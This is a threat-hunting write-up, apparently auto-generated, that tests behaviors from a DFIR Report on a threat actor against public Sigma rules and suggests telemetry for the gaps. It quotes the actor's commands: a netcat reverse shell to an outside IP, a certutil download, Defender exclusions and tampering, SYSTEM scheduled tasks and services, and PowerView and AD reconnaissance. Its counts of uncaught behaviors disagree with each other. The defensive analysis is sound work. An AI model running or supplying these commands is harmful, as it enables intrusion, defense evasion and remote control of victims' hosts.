---
title: "Get-DomainGroup: reported by The DFIR Report, missed by public Sigma rules"
date: 2026-12-26
type: backlog
description: 48 behaviors from The DFIR Report, replayed against public Sigma rules. 23 without an alerting rule.
tags:
  - cybersecurity
  - threathunting
  - windows
  - linux
reports:
  - 2023-12-18-dfir-report-lets-opendir-some-presents-an-analysis-of-a-persistent-actors
programs:
  - schtasks.exe
  - net.exe
  - ssh.exe
  - powershell.exe
  - reg.exe
  - certutil.exe
  - nc
  - sc.exe
  - echo
assisted: false
sigma: 7e5653f48a85fd2e12f79f2ead7451776e49dce0
---

The DFIR Report published [Lets Open(Dir) Some Presents: An Analysis of a Persistent Actor's Activity](https://thedfirreport.com/2023/12/18/lets-opendir-some-presents-an-analysis-of-a-persistent-actors-activity/) on December 18, 2023. The report is not new, but the gap it leaves in public rules is still open. HuntDeck found 48 behaviors in it that can be tested, and replayed them against 2,358 public Sigma rules. Of those, 21 trigger an alerting rule, 22 trigger nothing, four are everyday commands that no rule should alert on and one depends on detail the report leaves out.

## What was reported

In the publisher's words:

> This report is a little different than our typical content. We were able to analyze data from a perspective we typically don't get to see... a threat actor's host! In early November, we came across an open directory that included more than a year of historical threat actor activity.

## What public rules miss

Four of the 16 are below. The full list is on the [evidence page](https://cybrintl.github.io/huntdeck/reports/2023-12-18-dfir-report-lets-opendir-some-presents-an-analysis-of-a-persistent-actors/).

### Get-DomainGroup

```text
Get-DomainGroup | Out-File -FilePath .\intelwind.txt
Get-DomainUser | Out-File -FilePath .\DomainUsers.txt
```

No rule in the public set fires on any of these. The nearest rule is [Computer Discovery And Export Via Get-ADComputer Cmdlet - PowerShell](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/powershell/powershell_script/posh_ps_computer_discovery_get_adcomputer.yml) by Nasreddine Bencherchali (Nextron Systems). It wants the rest of the script to contain all of `Get-ADComputer` and `-Filter \*`, which the reported text lacks.

**Where to look.** You need PowerShell script block text: Microsoft-Windows-PowerShell/Operational event 4104, with script block logging enabled. Without the policy, Windows only logs blocks it already considers suspicious. Strings worth searching together: `Get-DomainGroup`, `.\intelwind.txt` and `-FilePath`.

Published content on the same behavior, matched by text and not evaluated here:

- Splunk rule: [GetDomainGroup with PowerShell](https://github.com/splunk/security_content/blob/develop/detections/endpoint/getdomaingroup_with_powershell.yml), which also names `get-domaingroup`
- Splunk hunt: [Elevated Group Discovery with PowerView](https://github.com/splunk/security_content/blob/develop/detections/endpoint/elevated_group_discovery_with_powerview.yml), which also names `get-domaingroup`
- Microsoft KQL rule: [Suspicious Powershell Commandlet Executed](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/SuspiciousPowerShellCommandExecuted.yaml), which also names `get-domaingroup`
- Elastic rule: [Potential PowerShell HackTool Script by Function Names](https://github.com/elastic/detection-rules/blob/main/rules/windows/execution_posh_hacktool_functions.toml), which also names `get-domaingroup`

### schtasks /run

```text
C:\Windows\system32\schtasks.exe /run /tn MicrosoftEdgeUpdateTaskMachineUC
```

This passes through the public rule set without a match. The nearest rule is [Potential Persistence Via Microsoft Compatibility Appraiser](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_schtasks_persistence_windows_telemetry.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=f548a603-c9f2-4c89-b511-b089f7e94549)) by Sreeman. It wants the command line to contain `\Application Experience\Microsoft Compatibility Appraiser`, which the reported text lacks. HuntDeck has it from two reports, the first from February 6, 2023.

**Baseline.** Software updaters and management tools create tasks in volume, usually with a consistent name and a signed binary as the action. It ran on four of the seven clean Windows machines that HuntDeck compares with.

**Worth a look.** Tasks that run as SYSTEM from ProgramData, Temp or a user profile, a create followed by a run and a delete within minutes, and vendor-style names whose action is not that vendor's binary.

**Where to look.** You need process creation with the full command line: Security event 4688, with "Include command line in process creation events" enabled; Sysmon event 1; Defender XDR DeviceProcessEvents. Event 4688 omits the command line by default. Confirm the policy before reading an empty result as good news. Strings worth searching together: `schtasks.exe` and `/run`.

### Get-ADUser

```text
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
```

No rule in the public set fires on this as reported.

**Where to look.** Same telemetry as above. Strings worth searching together: `Get-ADUser`, `ServicePrincipalName` and `-Properties`.

Published content on the same behavior, matched by text and not evaluated here:

- Splunk hunt: [Get ADUser with PowerShell](https://github.com/splunk/security_content/blob/develop/detections/endpoint/get_aduser_with_powershell.yml), which also names `get-aduser`
- Splunk hunt: [Get ADUser with PowerShell Script Block](https://github.com/splunk/security_content/blob/develop/detections/endpoint/get_aduser_with_powershell_script_block.yml), which also names `get-aduser`
- Microsoft KQL rule: [Suspicious Powershell Commandlet Executed](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/SuspiciousPowerShellCommandExecuted.yaml), which also names `get-aduser`
- Microsoft KQL hunt: [Suspicious Powershell Commandlet Execution](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Hunting%20Queries/SuspiciousPowerShellCommandExecution.yaml), which also names `get-aduser`
- HEARTH hunt: [B029: Akira operators, arriving via a Bumblebee loader that stages an AdaptixC2 beacon before hands-on-keyboard...](https://github.com/THORCollective/HEARTH/blob/main/Embers/B029.md), which also names `get-aduser`

### Get-DomainComputer

```text
Get-DomainComputer -Ping -Properties OperatingSystem, Name, DnsHostName | Sort-Object -Property DnsHostName
Get-DomainComputer -Properties OperatingSystem, Name, DnsHostName | Sort-Object -Property DnsHostName
```

No rule in the public set fires on any of these.

**Where to look.** Same telemetry as above. Strings worth searching together: `Get-DomainComputer`, `OperatingSystem` and `-Properties`.

Published content on the same behavior, matched by text and not evaluated here:

- Splunk rule: [GetDomainComputer with PowerShell](https://github.com/splunk/security_content/blob/develop/detections/endpoint/getdomaincomputer_with_powershell.yml), which also names `get-domaincomputer`
- Microsoft KQL rule: [Suspicious Powershell Commandlet Executed](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/SuspiciousPowerShellCommandExecuted.yaml), which also names `get-domaincomputer`
- Splunk rule: [GetDomainComputer with PowerShell Script Block](https://github.com/splunk/security_content/blob/develop/detections/endpoint/getdomaincomputer_with_powershell_script_block.yml), which also names `get-domaincomputer`

## What public rules catch

Check that these are deployed before spending time on the gaps.

| Reported | Earliest rule that fires | KQL | Level | Rule created |
| --- | --- | --- | --- | --- |
| `net group "Domain admins" /DOMAIN` | [Suspicious Group And Account Reconnaissance Activity Using Net.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_net_groups_and_accounts_recon.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=d95de845-b83c-4a9a-8a6a-4fc802ebf6c0) | medium | 2019-01-16 |
| `reg query "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions" /s` and one similar | [Reg Add Suspicious Paths](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_reg_susp_paths.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=b7e2a8d4-74bb-4b78-adc9-3f92af2d4829) | high | 2022-08-19 |
| `certutil.exe -urlcache -split -f https://raw.githubusercontent.com/PowerShel ...` | [Suspicious Program Names](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_susp_progname.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=efdd8dd5-cee8-4e59-9390-7d4d5e4dd6f6) | high | 2022-02-11 |
| `nc -e /bin/bash 104.200.67.3 1608 2> /dev/null` | [Potential Netcat Reverse Shell Execution](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/linux/process_creation/proc_creation_lnx_netcat_reverse_shell.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=7f734ed0-4f47-46c0-837f-6ee62505abd9) | high | 2023-04-07 |
| `sc create winmo displayname=discord binpath=C:\programdata\mdsn\svchost.exe ...` | [Suspicious New Service Creation](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_susp_service_creation.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=17a1be64-8d88-40bf-b5ff-a4f7a50ebcc8) | high | 2022-07-14 |
| `schtasks /create /RL HIGHEST /RU "NT AUTHORITY\SYSTEM" /sc minute /mo 30 /tn ...` | [Suspicious Command Patterns In Scheduled Task Creation](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_schtasks_susp_pattern.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=f2c64357-b1d2-41b7-849f-34d2682c0fad) | high | 2022-02-23 |
| `Add-MpPreference -ExclusionPath "C:\Windows\Temp"` and one similar | [Windows Defender Exclusions Added - PowerShell](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/powershell/powershell_script/posh_ps_win_defender_exclusions_added.yml) | none | medium | 2022-09-16 |
| `Find-DomainUserLocation -Domain Exchange \| Select-Object UserName, SessionFr ...` and three similar | [PowerView PowerShell Cmdlets - ScriptBlock](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/powershell/powershell_script/posh_ps_powerview_malicious_commandlets.yml) | none | high | 2021-05-18 |
| `New-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender" ...` | [Disable Windows Defender Functionalities Via Registry Keys](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/registry/registry_set/registry_set_windows_defender_tamper.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=0eb46774-f1ab-4a74-8238-1155855f2263) | high | 2022-08-01 |
| `Set-MpPreference -DisableScriptScanning $True` and one similar | [Tamper Windows Defender - ScriptBlockLogging](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/powershell/powershell_script/posh_ps_tamper_windows_defender_set_mp.yml) | none | high | 2022-01-16 |

The KQL runs in Microsoft Defender XDR, and in Microsoft Sentinel when the Defender tables are connected. It is the Sigma rule in another language, translated by pySigma.

## Everyday commands

The report also shows `powershell -c Get-Service`, `echo %logonserver%`, `echo %user%` and `powershell -c echo %UERNAME%`. Administrators run commands like these all day, so a rule on them would drown the queue. They help once a host is already suspect.

ATT&CK techniques cited by the report: [T1595.001](https://attack.mitre.org/techniques/T1595/001/), [T1595.002](https://attack.mitre.org/techniques/T1595/002/), [T1595.003](https://attack.mitre.org/techniques/T1595/003/), [T1596](https://attack.mitre.org/techniques/T1596/), [T1190](https://attack.mitre.org/techniques/T1190/), [T1059.003](https://attack.mitre.org/techniques/T1059/003/), [T1059.001](https://attack.mitre.org/techniques/T1059/001/), [T1204.002](https://attack.mitre.org/techniques/T1204/002/), [T1505.003](https://attack.mitre.org/techniques/T1505/003/), [T1569.002](https://attack.mitre.org/techniques/T1569/002/), [T1053.005](https://attack.mitre.org/techniques/T1053/005/), [T1546.004](https://attack.mitre.org/techniques/T1546/004/).

## Limits

These results describe rule logic against reported text. Your field mappings, exclusions and log coverage decide what happens in production.

Compiled by [HuntDeck](https://cybrintl.github.io/huntdeck/), an open-source pipeline, from public reporting and [SigmaHQ commit 7e5653f](https://github.com/SigmaHQ/sigma/tree/7e5653f48a85fd2e12f79f2ead7451776e49dce0). Sigma rules are credited to their authors under the Detection Rule License. The [method](https://cybrintl.github.io/huntdeck/method/) explains how each verdict is reached.
